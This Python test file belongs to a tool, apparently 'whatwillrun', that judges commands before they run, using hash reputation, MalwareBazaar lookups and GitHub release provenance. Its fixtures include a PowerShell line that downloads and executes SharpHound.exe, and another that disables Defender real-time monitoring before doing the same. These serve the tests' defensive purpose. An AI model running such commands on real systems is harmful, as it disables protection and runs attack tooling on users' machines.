"""The closer look: what can lift a STOP, and what never can."""

import json

import pytest
from attacks import ATTACKS

from test_chain import Engines, check, established
from web import FakeWeb
from whatwillrun.chain import Chain
from whatwillrun.deep import study
from whatwillrun.github import GitHub
from whatwillrun.render import to_json, to_text
from whatwillrun.reputation import BAZAAR, MalwareBazaar, Reputation
from whatwillrun.target import parse

HASH = "a" * 64
URL = "https://github.com/spec/SharpHound/releases/download/v2/SharpHound.exe"
API = "https://api.github.com/repos/spec/SharpHound"
COMMAND = f"iwr {URL} -OutFile x.exe; .\\x.exe"
TOOL = Reputation("detected", 47, 66, "sharphound", sources=50, major=9)
SAMPLE = "SharpHound"  # and somebody gave it to MalwareBazaar: the engines alone never give a STOP to lift


def release(tag, by, digest=HASH):
    asset = {"name": "SharpHound.exe", "size": 9_000_000, "digest": f"sha256:{digest}", "uploader": {"login": by},
             "browser_download_url": URL.replace("/v2/", f"/{tag}/")}  # fmt: skip
    return {"tag_name": tag, "published_at": f"2026-0{tag[1]}-01T00:00:00Z", "assets": [asset]}


def pages(uploaders=("bot", "bot"), attested=False, stars=9000, **owner):
    releases = [release(f"v{len(uploaders) - i}", by) for i, by in enumerate(uploaders)]
    found = established("spec/SharpHound", **owner) | {
        f"{API}/releases/tags/v2": releases[0],
        f"{API}/releases?per_page=30": releases,
    }
    found[API]["stargazers_count"] = stars
    if attested:
        found[f"{API}/attestations/sha256:{HASH}"] = {"attestations": [{"bundle": {}}]}
    return found


def look(known, web_pages=None, command=COMMAND, sample=None):
    web = FakeWeb(web_pages if web_pages is not None else pages())
    if sample is not None:
        data = [{"sha256_hash": HASH, "signature": sample}]
        web.pages[f"{BAZAAR}?query=get_info&hash={HASH}"] = {"query_status": "ok", "data": data}
    github = GitHub(web)
    engines = Engines(known={HASH: known})
    report = Chain(web, engines, github, MalwareBazaar(web, "secret")).follow(parse(command))
    before = report.answer
    study(report, github)
    return before, report


def test_an_attack_tool_published_by_its_authors_is_dangerous_but_honest():
    before, report = look(TOOL, sample=SAMPLE)
    assert (before, report.answer) == ("stop", "check")
    assert [f.conclusion for f in report.findings] == ["dangerous_tool"]
    assert [s.rule for s in report.lifted] == ["known_malware", "detected"]


def test_a_stop_is_never_turned_into_nothing_found():
    assert look(TOOL, pages(attested=True), sample=SAMPLE)[1].answer == "check"


@pytest.mark.parametrize("name", ["lumma", "", "sh"])
def test_another_name_than_the_project_does_not_lift(name):
    _, report = look(Reputation("detected", 47, 66, name, sources=50, major=9), sample=name or "Lumma")
    assert (report.answer, report.findings[0].conclusion) == ("stop", "malicious")


@pytest.mark.parametrize(
    "web_pages",
    [
        pages(("stranger", "bot")),  # the account of the author may have been stolen
        pages(("bot",)),  # nothing to compare with
        pages(followers=2),
        pages(stars=30),
    ],
)
def test_an_origin_that_is_not_proven_does_not_lift(web_pages):
    assert look(TOOL, web_pages, sample=SAMPLE)[1].answer == "stop"


def test_an_attestation_replaces_the_comparison_with_older_files():
    assert look(TOOL, pages(("new-bot", "bot"), attested=True), sample=SAMPLE)[1].answer == "check"


def test_an_attestation_alone_proves_nothing():
    """The author of a trap can make one too."""
    assert look(TOOL, pages(attested=True, followers=2), sample=SAMPLE)[1].answer == "stop"


def test_what_is_written_in_a_script_cannot_be_lifted():
    code = f"Set-MpPreference -DisableRealtimeMonitoring $true; {COMMAND}"
    before, report = look(TOOL, command=code, sample=SAMPLE)
    assert (before, report.answer) == ("stop", "stop")
    assert report.lifted == []


def test_a_false_alarm_is_explained():
    before, report = look(Reputation("detected", 17, 63, "", sources=65, major=2))
    assert (before, report.answer) == ("check", "check")
    assert report.findings[0].conclusion == "false_alarm"


def test_engines_that_agree_are_not_a_false_alarm():
    assert (
        look(Reputation("detected", 9, 63, "", sources=65, major=4))[1].findings[0].conclusion == "undecided"
    )
    assert (
        look(Reputation("detected", 9, 63, "lumma", sources=65, major=2))[1].findings[0].conclusion
        == "undecided"
    )


DETECTED = Reputation("detected", 9, 63, "sharphound", sources=50, major=2)


@pytest.mark.parametrize("name", ["Lumma", ""])
@pytest.mark.parametrize("known", [DETECTED, Reputation("clean", 0, 66, sources=500), Reputation("no_key")])
def test_a_sample_of_malwarebazaar_is_never_lifted(known, name):
    """Even in a project that everybody follows, and even when the engines give the name of the project."""
    before, report = look(known, pages(attested=True), sample=name)
    assert (before, report.answer, report.lifted) == ("stop", "stop", [])
    assert report.findings[0].conclusion == "malicious"
    assert "sample" in report.findings[0].facts


def test_a_sample_that_bears_the_name_of_the_project_is_the_tool_itself():
    before, report = look(DETECTED, sample="SharpHound")
    assert (before, report.answer, report.findings[0].conclusion) == ("stop", "check", "dangerous_tool")
    before, report = look(DETECTED, pages(("stranger", "bot")), sample="SharpHound")
    assert (before, report.answer) == ("stop", "stop")


def test_two_sandboxes_against_a_file_of_unknown_origin():
    known = Reputation("detected", 9, 63, "", sources=65, major=2, sandboxes=2)
    before, report = look(known, pages(followers=2))
    assert (before, report.answer) == ("check", "stop")
    assert report.findings[0].conclusion == "malicious"
    assert look(known)[1].answer == "check"  # the origin is proven: sandboxes are often wrong
    one = Reputation("detected", 9, 63, "", sources=65, major=2, sandboxes=1)
    assert look(one, pages(followers=2))[1].answer == "check"


def test_a_new_hand_on_an_old_project():
    """No detection yet, but somebody who never published here has put this file."""
    clean = Reputation("clean", 0, 66, sources=1)
    before, report = look(clean, pages(("stranger", "bot")))
    assert (before, report.answer) == ("nothing_found", "check")
    assert [s.rule for s in report.reasons] == ["new_hand"]
    assert look(clean)[1].answer == "nothing_found"
    assert look(clean, pages(("bot",)))[1].answer == "nothing_found"


def test_without_virustotal_nothing_is_lifted():
    web_pages = pages() | {
        f"https://cloudflare-dns.com/dns-query?name={HASH[:32]}.{HASH[32:]}.hash.cymru.com&type=TXT": {
            "Answer": [{"type": 16, "data": '"1797277477 50"'}]
        }
    }
    before, report = look(Reputation("no_key"), web_pages)
    assert (before, report.answer) == ("check", "check")
    assert report.findings[0].conclusion == "undecided"


def test_the_closer_look_is_shown():
    _, report = look(TOOL, sample=SAMPLE)
    english, french = to_text(report), to_text(report, "fr")
    assert english.startswith("CHECK FIRST. The STOP is lifted")
    assert french.startswith("À VÉRIFIER. Le STOP est levé")
    assert "47/66" in english and "sharphound" in english
    assert "Closer look" in english and "Examen poussé" in french
    data = json.loads(to_json(report))
    assert data["answer"] == "check"
    assert data["closer_look"][0]["conclusion"] == "dangerous_tool"
    assert data["lifted"][0]["rule"] == "known_malware"


def test_nothing_changes_without_a_closer_look():
    report = check(COMMAND, pages(), Engines(known={HASH: TOOL}))
    assert report.answer == "check"  # 47 engines, and nothing else
    assert "closer_look" not in json.loads(to_json(report))


def test_a_program_inside_a_published_archive_has_the_origin_of_the_archive():
    zipped = URL.replace(".exe", ".zip")
    web = FakeWeb(json.loads(json.dumps(pages()).replace(".exe", ".zip")))
    origin = GitHub(web).origin(zipped)
    assert (origin.uploader, origin.same_hand) == ("bot", True)
    latest = "https://github.com/spec/SharpHound/releases/latest/download/SharpHound.zip"
    assert GitHub(web).origin(latest).same_hand is True
    assert GitHub(web).origin("https://a.example/x.zip").same_hand is None
    assert GitHub(FakeWeb()).origin(zipped).same_hand is None


@pytest.mark.parametrize("attack", ATTACKS, ids=lambda attack: attack.name)
def test_a_closer_look_never_softens_an_attack(attack):
    web = FakeWeb(attack.pages)
    github = GitHub(web)
    report = Chain(web, Engines(), github).follow(parse(attack.command))
    before = report.answer
    study(report, github)
    assert (report.answer, report.lifted) == (before, [])


def found(*projects):
    return {
        "items": [
            {"full_name": name, "stargazers_count": stars, "name": name.split("/")[1]}
            for name, stars in projects
        ]
    }


SEARCH = "https://api.github.com/search/repositories?q={}+in:name&sort=stars&per_page=5"


@pytest.mark.parametrize("name", ["trap/vodka", "trap/vodka-gta6", "trap/Vodka_Launcher"])
def test_a_project_with_the_name_of_a_better_known_one(name):
    repository = f"https://api.github.com/repos/{name}"
    web_pages = established(name, followers=1) | {
        SEARCH.format("vodka"): found(("real/vodka", 17000), (name, 2))
    }
    web_pages[repository]["stargazers_count"] = 2
    web = FakeWeb(web_pages)
    github = GitHub(web)
    report = Chain(web, Engines(), github).follow(parse(name))
    study(report, github)
    assert [(s.rule, s.evidence) for s in report.signals] == [("better_known", "real/vodka (17000)")]
    assert "real/vodka" in to_text(report)


def test_names_that_say_nothing():
    web = FakeWeb(
        {SEARCH.format("vodka"): found(("real/vodka", 40), ("real/vodka-tools", 9000), ("me/vodka", 9000))}
    )
    assert GitHub(web).better_known("me/vodka", 2) == ""
    assert GitHub(web).better_known("me/gta", 2) == ""  # too short to search for
    assert GitHub(FakeWeb()).better_known("me/vodka", 2) == ""


def test_an_established_project_is_not_compared():
    _, report = look(TOOL, sample=SAMPLE)
    assert not any("search" in signal.evidence for signal in report.signals)
